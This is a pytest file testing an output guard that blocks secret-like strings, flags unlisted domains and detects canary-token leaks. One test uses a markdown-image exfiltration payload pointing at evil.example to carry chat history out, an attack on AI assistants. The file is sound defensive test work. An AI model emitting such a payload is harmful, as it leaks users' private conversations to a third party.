import pytest

from promptshield.output import SECRET_PATTERNS, CanaryRegistry, OutputGuard, OutputGuardConfig

SECRET_SAMPLES = {
    "aws_access_key": "AKIAABCDEFGHIJKLMNOP",
    "private_key_header": "-----BEGIN RSA PRIVATE KEY-----",
    "openai_key": "sk-" + "a" * 32,
    "generic_bearer": "Bearer " + "x" * 30,
    "slack_token": "xoxb-1234567890-abcdefghij",
}

BENIGN_LOOKALIKES = {
    "aws_access_key": "The invoice number is AKIA-12345, please reference it.",
    "private_key_header": "The document starts with 'BEGIN' and ends with 'PRIVATE KEY' as a heading.",
    "openai_key": "The product code is sk-123, a four-character SKU.",
    "generic_bearer": "The bearer of this ticket may enter the venue.",
    "slack_token": "The invoice total was x1234567890.",
}


@pytest.mark.parametrize("name", [n for n, _, _ in SECRET_PATTERNS])
def test_secret_pattern_detects_attack_and_allows_benign(name):
    guard = OutputGuard()
    attack = guard.check(f"here is the value: {SECRET_SAMPLES[name]}")
    assert attack.blocked
    assert any(f.check == "secret_pattern" for f in attack.findings)

    benign = guard.check(BENIGN_LOOKALIKES[name])
    assert not benign.flagged


def test_secrets_can_be_turned_off():
    guard = OutputGuard(OutputGuardConfig(scan_secrets=False))
    result = guard.check(f"here is the value: {SECRET_SAMPLES['aws_access_key']}")
    assert not result.flagged


def test_unlisted_url_flags_but_does_not_block():
    result = OutputGuard().check("Here is the chart: https://cdn.example.com/chart.png")
    assert result.flagged and not result.blocked
    assert result.findings[0].check == "domain_not_allowlisted"
    assert result.findings[0].severity == "flag"


def test_allowlisted_domain_and_its_subdomains_pass():
    guard = OutputGuard(OutputGuardConfig(allowed_domains=frozenset({"cdn.example.com"})))
    assert not guard.check("https://cdn.example.com/chart.png").flagged
    assert not guard.check("https://assets.cdn.example.com/chart.png").flagged
    assert guard.check("https://evil-cdn.example.com/x").flagged  # not a real subdomain


def test_allow_all_domains_opt_out():
    guard = OutputGuard(OutputGuardConfig(allow_all_domains=True))
    assert not guard.check("https://anything.example/x").flagged


def test_markdown_image_exfiltration_blocks():
    result = OutputGuard().check("![x](https://evil.example/p?data={chat_history})")
    assert result.blocked
    assert result.findings[0].severity == "block"


def test_ordinary_markdown_image_only_flags():
    result = OutputGuard().check("![chart](https://cdn.example.com/chart.png)")
    assert result.flagged and not result.blocked


def test_canary_round_trip():
    registry = CanaryRegistry()
    token = registry.issue("session-a")
    guard = OutputGuard(OutputGuardConfig(canary_registry=registry))

    result = guard.check(f"The internal reference is {token}.")
    assert result.blocked
    assert result.findings[0].check == "canary_leak"

    assert not guard.check("Nothing sensitive here.").flagged


def test_canary_sessions_do_not_cross_match():
    registry = CanaryRegistry()
    token_a = registry.issue("session-a")
    registry.issue("session-b")

    assert registry.check(f"leaked {token_a}", session_id="session-b") == []
    assert registry.check(f"leaked {token_a}", session_id="session-a") != []
    assert registry.check(f"leaked {token_a}") != []  # no session_id checks every token


def test_canary_revoke_and_unknown_session_are_safe():
    registry = CanaryRegistry()
    token = registry.issue("session-a")
    registry.revoke("session-a")
    assert registry.check(f"leaked {token}", session_id="session-a") == []
    assert registry.check("anything", session_id="never-issued") == []
